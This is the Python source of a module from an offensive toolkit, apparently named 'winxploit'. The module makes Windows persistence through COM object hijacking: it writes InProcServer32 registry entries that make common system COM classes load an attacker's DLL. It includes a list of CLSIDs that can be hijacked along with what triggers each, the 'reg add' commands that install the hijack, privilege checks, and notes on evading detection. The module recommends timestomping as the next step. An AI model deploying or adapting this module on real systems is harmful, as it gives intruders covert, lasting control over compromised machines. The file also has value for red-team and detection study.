"""
winxploit.modules.persistence.com_hijack - COM Object Hijack Persistence
==========================================================================

Establishes persistence by hijacking a COM object class identifier (CLSID).
Windows resolves COM objects by looking up their CLSID in the registry:

    1. ``HKCU\\Software\\Classes\\CLSID\\{...}\\InProcServer32`` (per-user)
    2. ``HKLM\\Software\\Classes\\CLSID\\{...}\\InProcServer32`` (machine-wide)

By creating a per-user entry that points to a malicious DLL, the attacker
intercepts COM object instantiation.  This is especially powerful for CLSIDs
that are loaded by system processes, scheduled tasks, or shell extensions.

**Mechanism**: When a process calls ``CoCreateInstance`` for a hijacked
CLSID, COM loads the attacker's DLL instead of (or before) the legitimate
server.  Commonly hijacked CLSIDs include shell extensions, event handlers,
and BITS callbacks.

OPSEC considerations:
    - **LOW** (detection difficulty): The registry key is a legitimate
      per-user COM override.  No new autorun entries are created in the
      traditional sense.  Most EDR products do not monitor the full CLSID
      namespace.
    - Sysmon Event ID 13 captures the registry write.
    - Sysmon Event ID 7 captures the module load.

Prerequisites:
    - Per-user scope: any user-level session.
    - Machine scope: local Administrator access.
    - The malicious DLL must be pre-compiled and deployed.

MITRE ATT&CK: T1546.015 (Event Triggered Execution: COM Object Hijacking)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Well-known hijackable CLSIDs
# ---------------------------------------------------------------------------

_HIJACKABLE_CLSIDS: dict[str, dict[str, str]] = {
    "{BCDE0395-E52F-467C-8E3D-C4579291692E}": {
        "name": "MMDeviceEnumerator",
        "description": "Audio device enumerator -- loaded by many applications",
        "trigger": "Any application using audio APIs",
    },
    "{00021401-0000-0000-C000-000000000046}": {
        "name": "ShellLink",
        "description": "Shell link handler -- loaded when shortcuts are resolved",
        "trigger": "Explorer shell link resolution",
    },
    "{4590F811-1D3A-11D0-891F-00AA004B2E24}": {
        "name": "WbemLocator",
        "description": "WMI WBEM locator -- loaded by WMI-using processes",
        "trigger": "Any WMI query",
    },
    "{F56F6FDD-AA9D-4618-A949-C1B91AF43B1A}": {
        "name": "TaskBand (Explorer)",
        "description": "Explorer taskband handler -- loaded at logon",
        "trigger": "User logon (Explorer startup)",
    },
    "{0358b920-0ac7-461f-98f4-58e32cd89148}": {
        "name": "PSFactoryBuffer",
        "description": "COM proxy/stub factory -- frequently loaded",
        "trigger": "Many COM-using applications",
    },
    "{C08AFD90-F2A1-11D1-8455-00A0C91F3880}": {
        "name": "StiSvc (Still Image)",
        "description": "Still Image service -- loaded by scanner/camera apps",
        "trigger": "Scanner or camera application launch",
    },
    "{9BA05972-F6A8-11CF-A442-00A0C90A8F39}": {
        "name": "ShellWindows",
        "description": "Shell Windows collection -- loaded by Explorer",
        "trigger": "Explorer shell startup",
    },
    "{D5E8041D-920F-45E9-B8FB-B1DEB82C6E5E}": {
        "name": "BITS IBackgroundCopyManager",
        "description": "Background Intelligent Transfer Service manager",
        "trigger": "Any BITS job creation/query",
    },
    "{0A29FF9E-7F9C-4437-8B11-F424491E3931}": {
        "name": "Cortana Runtime",
        "description": "Cortana/SearchUI runtime class -- loaded by SearchUI.exe",
        "trigger": "Search UI / Cortana activation (logon, search bar click)",
    },
}


class COMHijackPersistence(BaseModule):
    """Establish persistence via COM object CLSID hijacking.

    Creates a per-user or machine-wide ``InProcServer32`` registry entry
    for a selected CLSID that points to an attacker-controlled DLL.  When
    any process instantiates the hijacked CLSID, the malicious DLL is loaded.

    Workflow:
        1. Validate the CLSID and target scope.
        2. Check whether the CLSID is already hijacked.
        3. Create the registry key with the malicious DLL path.
        4. Set the ``ThreadingModel`` value.
        5. Verify the hijack.
        6. Record artifacts for cleanup.
    """

    # -- Module metadata ----------------------------------------------------

    name = "persistence/com_hijack"
    description = (
        "Hijack a COM object CLSID to load a malicious DLL when the "
        "object is instantiated by any application"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1546/015/",
        "https://bohops.com/2018/06/28/abusing-com-registry-structure-clsid-localserver32-inprocserver32/",
        "https://www.elastic.co/blog/how-hunt-for-persistence-using-elastic",
    ]
    mitre_attack = ["T1546.015"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "Registry key/value creation under HKCU/HKLM CLSID (Sysmon Event ID 12/13)",
        "DLL file on disk (Sysmon Event ID 11)",
        "Module load of malicious DLL (Sysmon Event ID 7)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Internal state -----------------------------------------------------

    _hijack_created: bool
    _reg_key: str
    _clsid: str

    def __init__(self) -> None:
        self._hijack_created = False
        self._reg_key = ""
        self._clsid = ""
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="CLSID",
            description=(
                "Target CLSID to hijack (e.g. "
                "'{BCDE0395-E52F-467C-8E3D-C4579291692E}')"
            ),
            option_type=OptionType.STRING,
            required=True,
            default="{BCDE0395-E52F-467C-8E3D-C4579291692E}",
        )
        self.register_option(
            name="DLL_PATH",
            description="Full path to the malicious DLL on the target",
            option_type=OptionType.PATH,
            required=True,
        )
        self.register_option(
            name="SCOPE",
            description="Registry scope (user = HKCU, machine = HKLM)",
            option_type=OptionType.ENUM,
            required=True,
            default="user",
            choices=["user", "machine"],
        )
        self.register_option(
            name="TARGET_CLSID_LIST",
            description="List available hijackable CLSIDs (set to 'list')",
            option_type=OptionType.STRING,
            required=False,
            default="",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Pre-flight checks for COM hijack persistence.

        Validates:
            1. Target is Windows.
            2. CLSID format is valid.
            3. Appropriate privileges for selected scope.
            4. CLSID is not already hijacked at the target scope.
        """
        clsid = self.get_option("CLSID")
        scope = str(self.get_option("SCOPE")).lower()

        try:
            stdout, _, rc = await self._exec(session, "ver")
            if rc != 0 or "windows" not in stdout.lower():
                return CheckResult.not_vulnerable(
                    details="Target does not appear to be Windows"
                )

            # Validate CLSID format
            if not re.match(
                r"^\{[0-9A-Fa-f]{8}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-"
                r"[0-9A-Fa-f]{4}-[0-9A-Fa-f]{12}\}$",
                clsid,
            ):
                return CheckResult.not_vulnerable(
                    details=f"Invalid CLSID format: {clsid}"
                )

            # Privilege check for machine scope
            if scope == "machine":
                is_admin = await self._is_admin(session)
                if not is_admin:
                    return CheckResult.not_vulnerable(
                        details="Machine-scope COM hijack requires Administrator privileges"
                    )

            # Build the registry key path
            hive = "HKCU" if scope == "user" else "HKLM"
            reg_key = f"{hive}\\Software\\Classes\\CLSID\\{clsid}\\InProcServer32"

            # Check for existing hijack
            stdout, _, rc = await self._exec(
                session, f'reg query "{reg_key}" 2>nul'
            )
            if rc == 0 and "inprocserver32" in stdout.lower():
                return CheckResult(
                    vulnerable=True,
                    confidence=0.8,
                    details=(
                        f"COM CLSID {clsid} already has an InProcServer32 "
                        f"entry at {hive} scope -- will overwrite"
                    ),
                )

            # Provide info about known CLSIDs
            clsid_info = _HIJACKABLE_CLSIDS.get(clsid, {})
            detail_extra = ""
            if clsid_info:
                detail_extra = (
                    f" -- Known hijackable: {clsid_info['name']} "
                    f"({clsid_info['description']})"
                )

            return CheckResult.likely_vulnerable(
                confidence=0.9,
                details=(
                    f"COM hijack available for CLSID {clsid} "
                    f"at {hive} scope{detail_extra}"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Install the COM hijack for persistence.

        Steps:
            1. Validate CLSID and privileges.
            2. Create the InProcServer32 registry key.
            3. Set the default value to the malicious DLL path.
            4. Set the ThreadingModel value.
            5. Verify the hijack.
            6. Record artifacts.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  Persistence -- COM Object Hijack")
        output_lines.append("=" * 70)
        output_lines.append("")

        # Show available CLSIDs if requested
        target_list = self.get_option("TARGET_CLSID_LIST")
        if target_list and str(target_list).lower() == "list":
            output_lines.append("[*] Known hijackable CLSIDs:")
            output_lines.append("")
            for cid, info in _HIJACKABLE_CLSIDS.items():
                output_lines.append(f"    {cid}")
                output_lines.append(f"      Name    : {info['name']}")
                output_lines.append(f"      Desc    : {info['description']}")
                output_lines.append(f"      Trigger : {info['trigger']}")
                output_lines.append("")
            return ModuleResult.ok(output="\n".join(output_lines))

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        clsid = self.get_option("CLSID")
        dll_path = self.get_option("DLL_PATH")
        scope = str(self.get_option("SCOPE")).lower()

        # Sanitize user-provided inputs to prevent command injection
        try:
            dll_path = sanitize_command_arg(dll_path)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Input validation failed: {exc}"
            )

        hive = "HKCU" if scope == "user" else "HKLM"
        reg_key = f"{hive}\\Software\\Classes\\CLSID\\{clsid}\\InProcServer32"
        self._reg_key = reg_key
        self._clsid = clsid

        clsid_info = _HIJACKABLE_CLSIDS.get(clsid, {})

        output_lines.append(f"[*] CLSID          : {clsid}")
        if clsid_info:
            output_lines.append(f"[*] COM object     : {clsid_info['name']}")
            output_lines.append(f"[*] Trigger        : {clsid_info['trigger']}")
        output_lines.append(f"[*] DLL path       : {dll_path}")
        output_lines.append(f"[*] Scope          : {scope} ({hive})")
        output_lines.append(f"[*] Registry key   : {reg_key}")
        output_lines.append("")

        try:
            # Privilege check for machine scope
            if scope == "machine":
                output_lines.append(
                    "[*] Verifying Administrator privileges for machine scope ..."
                )
                is_admin = await self._is_admin(session)
                if not is_admin:
                    return ModuleResult.failure(
                        error="Machine-scope COM hijack requires Administrator privileges",
                        output="\n".join(output_lines),
                    )
                output_lines.append("[+] Administrator privileges confirmed")
                output_lines.append("")

            # Verify DLL exists
            output_lines.append("[*] Checking malicious DLL ...")
            stdout, _, rc = await self._exec(
                session,
                f'if exist "{dll_path}" (echo EXISTS) else (echo MISSING)',
            )
            if "MISSING" in stdout.upper():
                return ModuleResult.failure(
                    error=f"Malicious DLL not found at {dll_path}",
                    output="\n".join(output_lines),
                )
            output_lines.append(f"[+] DLL confirmed: {dll_path}")

            # Validate DLL is a valid PE file (check MZ header)
            output_lines.append("[*] Validating DLL PE header ...")
            stdout, _, rc = await self._exec(
                session,
                f'powershell.exe -NoProfile -Command "'
                f"$bytes = [System.IO.File]::ReadAllBytes('{dll_path}');"
                f"if ($bytes.Length -ge 2 -and $bytes[0] -eq 0x4D -and "
                f"$bytes[1] -eq 0x5A) {{ Write-Output 'VALID_PE' }} "
                f'else {{ Write-Output \'INVALID_PE\' }}"',
            )
            if "INVALID_PE" in stdout.upper():
                return ModuleResult.failure(
                    error=f"DLL at {dll_path} is not a valid PE file (missing MZ header)",
                    output="\n".join(output_lines),
                )
            if "VALID_PE" in stdout.upper():
                output_lines.append("[+] DLL PE header validated (MZ signature present)")
            else:
                output_lines.append("[!] Could not validate PE header (proceeding anyway)")
            output_lines.append("")

            # Create InProcServer32 key with default value
            output_lines.append("[*] Creating InProcServer32 registry key ...")
            _, stderr, rc = await self._exec(
                session,
                f'reg add "{reg_key}" /ve /t REG_SZ /d "{dll_path}" /f',
            )
            if rc != 0:
                error_detail = stderr.strip()
                return ModuleResult.failure(
                    error=f"Failed to create registry key: {error_detail}",
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] InProcServer32 default value set")

            # Set ThreadingModel
            _, stderr, rc = await self._exec(
                session,
                f'reg add "{reg_key}" /v "ThreadingModel" /t REG_SZ /d "Both" /f',
            )
            if rc == 0:
                output_lines.append("[+] ThreadingModel set to 'Both'")
            else:
                output_lines.append(
                    "[!] Failed to set ThreadingModel (non-critical)"
                )

            self._hijack_created = True
            output_lines.append("")

            # Record artifacts
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.REGISTRY,
                    path=reg_key,
                    action=ArtifactAction.CREATED,
                    cleanup_command=(
                        f'reg delete "{hive}\\Software\\Classes\\CLSID\\{clsid}" /f'
                    ),
                    description=(
                        f"COM hijack: CLSID {clsid} -> {dll_path}"
                    ),
                )
            )

            # Verify
            output_lines.append("[*] Verifying COM hijack ...")
            stdout, _, rc = await self._exec(
                session, f'reg query "{reg_key}" /ve 2>nul'
            )
            if rc == 0 and dll_path.lower() in stdout.lower():
                output_lines.append(
                    "[+] COM hijack verified -- DLL path matches"
                )
            else:
                output_lines.append(
                    "[!] Could not verify COM hijack (may still be active)"
                )
            output_lines.append("")

            # Summary
            output_lines.append("[*] Persistence summary:")
            output_lines.append(f"    CLSID    : {clsid}")
            if clsid_info:
                output_lines.append(f"    Object   : {clsid_info['name']}")
            output_lines.append(f"    DLL      : {dll_path}")
            output_lines.append(f"    Scope    : {scope}")
            output_lines.append(
                "    Note: DLL loads when any process instantiates "
                "this CLSID"
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"COM hijack persistence failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  PERSISTENCE INSTALLED")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": "com_object_hijack",
                "clsid": clsid,
                "clsid_name": clsid_info.get("name", "Unknown"),
                "dll_path": dll_path,
                "scope": scope,
                "registry_key": reg_key,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1546.015"],
            next_recommended=[
                "persistence/dll_hijack",
                "persistence/wmi_event",
                "evasion/timestomp",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the COM hijack registry key to undo persistence.

        Returns ``True`` if the registry key was successfully deleted.
        """
        if not self._hijack_created or not self._clsid:
            return True

        try:
            scope = str(self.get_option("SCOPE")).lower()
            hive = "HKCU" if scope == "user" else "HKLM"
            clsid_key = f"{hive}\\Software\\Classes\\CLSID\\{self._clsid}"

            _, _, rc = await self._exec(
                session, f'reg delete "{clsid_key}" /f'
            )
            if rc == 0:
                self._hijack_created = False
                return True

            # Verify deletion
            stdout, _, rc = await self._exec(
                session, f'reg query "{clsid_key}" 2>nul'
            )
            if rc != 0:
                self._hijack_created = False
                return True

            return False
        except Exception:
            return False

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _is_admin(self, session: Any) -> bool:
        """Return ``True`` if the session has Administrator access."""
        stdout, _, rc = await self._exec(session, "whoami /groups")
        if rc != 0:
            return False
        return (
            "S-1-5-32-544" in stdout
            and "high mandatory level" in stdout.lower()
        ) or "system mandatory level" in stdout.lower()
